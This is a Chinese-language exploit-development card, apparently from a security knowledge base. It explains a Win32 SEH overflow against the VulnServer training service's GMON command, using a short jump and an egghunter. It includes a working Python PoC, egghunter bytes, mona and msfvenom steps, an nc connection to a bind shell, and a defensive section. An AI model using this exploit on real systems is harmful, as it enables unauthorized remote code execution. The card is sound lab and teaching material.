---
id: binary-pwn-stack-win32-seh-shortjump-egghunter-gmon
title: Win32 SEH 覆盖后仅 4 字节 nSEH：短跳回退 50 字节接 egghunter，egg 与 shellcode 藏同一缓冲区头部
type: scenario
domain: binary
path: binary/pwn/stack
technique: win32-seh-nseh-shortjump-egghunter-same-buffer
aliases:
- VulnServer GMON
- SEH egghunter
- nSEH 短跳
- EB CE 回跳
- POP POP RET essfunc
- CAPT egg
- mona egg
- SEH 链覆盖
- egg 同缓冲区
tags:
- pwn
- stack
- windows
- win32
- seh
- egghunter
- vulnserver
- exploit-dev
- shellcode
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V754
  verified_at: '2026-11-14T12:27:31+08:00'
  notes: 已对照原文与全部 18 张图核对：图01 EIP=77C460C1 未覆盖而 SEH 链 00B7FFDC=41414141 CORRUPT；图02 findmsp nSEH 偏移 3495、handler 后 28 字节；图03/04 BBBB/CCCC 验证；图06 坏字符仅 00；图07 mona seh 首项 0x625010B4 essfunc.dll pop ebx;pop ebp;ret（ASLR/Rebase/SafeSEH=False）；图08/09 SHIFT+F9 到 0x625010B4 执行 POP POP RET；图10 EIP=00B7FFDC(nSEH)；图11 EB CE 回跳落 00B7FFAC；图12/13 egghunter 32 字节及首字节 66 81 CA FF 0F 一致；图14 msfvenom 355 字节；图15 布局 363+3084+32+16+nSEH+SEH；图16 内存 CAPTCAPT+shellcode；图17 4444 LISTENING；图18 XP shell。截图显示访问违例写 [00B80000]，佐证 handler 后仅 28 字节可控、D 区到页尾。与 GTER 卡 binary-pwn-stack-win32-short-buffer-egghunter-second-stage-other-commands（EIP+JMP ESP+其他命令二阶段）触发方式、跳转机制、egg 存放位置均不同，非同一利用链，保留两卡。原文未显式标注受影响版本（示例 vulnserver.exe），未设 versions；frontmatter 无 sources/source_url（全库惯例）。PoC 未在本机复跑。
---

## 一句话结论

当 Win32 服务的栈溢出覆盖的是 SEH 而不是 EIP、且 SEH 记录后只剩约 28 字节（放不下 32 字节 egghunter）时，把 SEH handler 改为模块内的 `POP POP RET`、在 4 字节 nSEH 里放短跳 `\xEB\xCE\x90\x90` 回退 50 字节，落到前段大缓冲区里的 egghunter；egg 标签（`CAPTCAPT`）与 msfvenom shellcode 放在同一溢出缓冲区最前面，egghunter 扫描进程内存命中后跳入执行，最终获得 bind shell。

## 原理

- **先判断覆盖点**：发送 `GMON /.:/` + 5000 个 `A` 后崩溃，调试器里 EIP 仍是 msvcrt 的地址（如 `0x77C460C1`，未被 `A` 覆盖），但 SEH 链显示 handler 为 `41414141`、下一记录 CORRUPT——说明溢出破坏的是栈上的 SEH 链，应走 SEH 利用路径而不是直接覆盖 EIP。
- **定位 nSEH/SEH 偏移与剩余空间**：`!mona pc 5000` 生成唯一串，`!mona findmsp` 输出 `SEH record (nseh field) at 0x00B7FFDC overwritten ... (offset 3495), followed by 28 bytes ... after the handler`。即 nSEH 字段在偏移 3495、handler 在 3499，SEH 记录之后只有 28 字节可控空间——小于 egghunter 所需的 32 字节。用 `BBBB`/`CCCC` 填充可在 SEH 链对话框中确认 nSEH=42424242、handler=43434343。
- **SEH 利用链的执行顺序**：异常分发时系统调用被覆盖的 handler。把 SEH 填为 `essfunc.dll` 中的 `POP POP RET`（`!mona seh` 给出 `0x625010B4`，模块 ASLR/Rebase/SafeSEH 均为 False），该 handler 返回后 `RET` 会弹到被覆盖的 nSEH 记录——攻击者由此获得 4 字节执行流控制。
- **4 字节限制与短跳**：nSEH 只有 4 字节，装不下 5 字节的近跳（`E9 rel32`），但够放 2 字节短跳加 2 个 NOP：`\xEB\xCE\x90\x90`。`EB rel8` 从下一条指令起算，`0xCE` 作为有符号数是 -50，目标 = nSEH 偏移 + 2 - 50 = 3495 + 2 - 50 = 3447。调试器验证：nSEH 在 `0x00B7FFDC`，跳转后 EIP 落在 `0x00B7FFAC`，正是 egghunter 第一条指令 `66 81 CA FF 0F`。
- **egghunter 与同缓冲区 egg**：`!mona egg -t CAPT` 生成 32 字节 egghunter：通过 `INT 2E` 逐页探测可访问内存，用 `SCASD` 连续两次比较标签 `CAPT`（小端 `0x54504143`）避免误报，命中后 `JMP EDI` 跳到标签后的 shellcode。偏移 3447 之前有 3447 字节可控空间，足以把 `CAPTCAPT` + 355 字节 shellcode 放在缓冲区最前面（紧跟 `GMON /.:/`），因此无需借助其他命令或连接把二阶段写入内存。
- **完整布局**（从缓冲区开头）：`CAPTCAPT` + shellcode（363 字节）→ `A` 填充 3084 字节 → 32 字节 egghunter → 16 字节 `A` → 4 字节 nSEH `EB CE 90 90` → 4 字节 SEH `B4 10 50 62` → `D` 填充。执行链：异常 → `POP POP RET` → nSEH 短跳回退 50 字节 → egghunter 扫描 → 命中 `CAPTCAPT` → 执行 msfvenom `windows/shell_bind_tcp`（355 字节，`EXITFUNC=thread`、`-b "\x00"`）→ 目标 `0.0.0.0:4444` LISTENING → nc 得到 shell。
- **为什么所有这些偏移能对上**：坏字符只有 `\x00`（发送 `\x01-\xff` 全字节表后回读确认），因此 `CAPT` 标签、`POP POP RET` 地址 `B4 10 50 62`、短跳操作码均可安全放入；缓冲区在栈上连续，egghunter 扫描到自身缓冲区即可命中。

## 触发条件

- 32 位 Windows 服务的栈溢出可覆盖 SEH 记录（nSEH 与 handler 均受控），且溢出点之前的缓冲区足够大、内容连续可控。
- SEH 记录之后的连续可控空间不足以容纳 egghunter 或完整 shellcode（本例仅 28 字节）。
- 进程加载了未启用 SafeSEH/ASLR 的模块，且存在地址字节不含坏字符的 `POP POP RET` gadget（示例 `essfunc.dll!0x625010B4`）。
- 栈/堆可执行（DEP 关闭）或已用 ROP 绕过 DEP；坏字符集已知。
- 授权实验环境；示例为 VulnServer 类带 `GMON /.:/` 命令的测试服务。

## 利用步骤

1. 发送 `GMON /.:/` + 5000 个 `A` 触发崩溃，在 Immunity/x64dbg 中确认 EIP 未被覆盖而 SEH 链被 `41414141` 破坏，确定走 SEH 路线。
2. `!mona pc 5000` 生成唯一串重发，`!mona findmsp` 得到 nSEH 偏移 3495、handler 在 3499、handler 之后仅 28 字节。
3. 用 `BBBB`（nSEH）与 `CCCC`（handler）验证偏移；再发送 `\x01-\xff` 字节表确认坏字符（本例仅 `\x00`）。
4. `!mona seh` 搜索 `POP POP RET`，选取无坏字符的地址（示例 `0x625010B4`，`essfunc.dll`）。
5. `!mona egg -t CAPT` 生成 32 字节 egghunter；用 `msfvenom -p windows/shell_bind_tcp EXITFUNC=thread -b "\x00" -f c` 生成 shellcode。
6. 计算短跳目标：nSEH 偏移 3495 + 2 - 50 = 3447，egghunter 放入偏移 3447 起 32 字节，nSEH 填 `\xEB\xCE\x90\x90`，SEH 填 `\xB4\x10\x50\x62`。
7. 组装：`CAPTCAPT` + shellcode + `A` 填充到 3447 + egghunter + `A` 填充到 3495 + nSEH + SEH + `D` 填充，通过 `GMON /.:/` 发送。
8. 目标 `netstat -an` 出现 `0.0.0.0:4444 LISTENING` 后，`nc <target> 4444` 连接获得命令执行。

## PoC

```python
#!/usr/bin/env python
import socket

host, port = "192.168.1.129", 9999

nseh = "\xEB\xCE\x90\x90"      # short jump -50：从 nSEH+2 回退到偏移 3447
seh  = "\xB4\x10\x50\x62"      # POP POP RET @ essfunc.dll 0x625010B4

egghunter = ("\x66\x81\xca\xff\x0f\x42\x52\x6a\x02\x58\xcd\x2e\x3c\x05\x5a\x74"
             "\xef\xb8\x43\x41\x50\x54\x8b\xfa\xaf\x75\xea\xaf\x75\xe7\xff\xe7")

# msfvenom -p windows/shell_bind_tcp EXITFUNC=thread -b "\x00" -f c
shellcode = "<355 字节 bind shellcode>"

buffer  = "CAPTCAPT" + shellcode                 # egg + 二阶段，位于同缓冲区头部
buffer += "A" * (3447 - len(buffer))             # 填充到 egghunter 起点
buffer += egghunter                              # 32 字节
buffer += "A" * (3495 - len(buffer))             # 填充到 nSEH
buffer += nseh
buffer += seh
buffer += "D" * (5000 - len(buffer))

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((host, port))
s.recv(1024)
s.send("GMON /.:/" + buffer)
s.recv(1024)
s.close()
```

```text
# 验证
netstat -an | findstr 4444      # 目标出现 LISTENING
nc <target> 4444                # 获得 shell
```

## 变体与关联

- **EIP 直接覆盖 + JMP ESP 的同类 egghunter 利用**：当溢出覆盖 EIP、EIP 后空间不足时，可 `JMP ESP` 后 5 字节近跳回大缓冲区，并把二阶段放在其他命令的常驻缓冲区，见 [[binary-pwn-stack-win32-short-buffer-egghunter-second-stage-other-commands]]；本卡与其差异在于 SEH 覆盖、4 字节 nSEH 短跳、egg 与 shellcode 同缓冲区。
- **SEH handler 直接指向缓冲区**：若模块未启用 SafeSEH/SEHOP 且栈可执行，可把 handler 直接覆盖为缓冲区地址并触发异常，见 [[code-analysis-reverse-windows-gs-seh-overwrite-bypass]]；GS+SafeSEH 组合场景见 [[code-analysis-reverse-windows-gs-safeseh-combined-two-stage-shellcode]]。
- **空间充足的简化**：若 SEH 后空间足够，可省略短跳与 egghunter，nSEH 直接跳转到紧随其后的 shellcode，或把 egghunter 直接放在 HANDLER 之后的 D 区。
- **标签与坏字符**：egg 标签需不含坏字符且不与内存中已有数据冲突（本例 `CAPT`/`CAPTCAPT`）；短跳偏移需按目标实际偏移重算。
- **DEP/ASLR 开启时**：需先 ROP 调用 `VirtualProtect`/`VirtualAlloc` 或走其他绕过路径，再执行 egghunter 与 shellcode。

## 检测与防御

- **编译与系统缓解**：启用 SafeSEH、SEHOP、/GS、ASLR 与 DEP；SEHOP 会校验异常链完整性，可阻断覆盖 handler 的利用；DEP 使栈数据不可执行，需额外 ROP 绕过。
- **服务端**：严格校验 `GMON /.:/` 之类命令参数长度与字符集，避免把用户输入复制进固定栈缓冲区；对异常崩溃做监控与自动重启，减少可利用窗口。
- **网络检测**：请求中出现超长重复字符、`CAPTCAPT`/`CAPT` 等 egg 标签、egghunter 特征字节（如 `66 81 CA FF 0F`、`CD 2E` 组合）、或 SEH gadget 地址字节（`B4 10 50 62` 等小端序列）可作为可疑利用流量告警。
- **测试侧提醒**：本卡是授权实验环境中的漏洞利用开发方法，地址/偏移必须按目标二进制与模块重新计算，不能直接照搬。
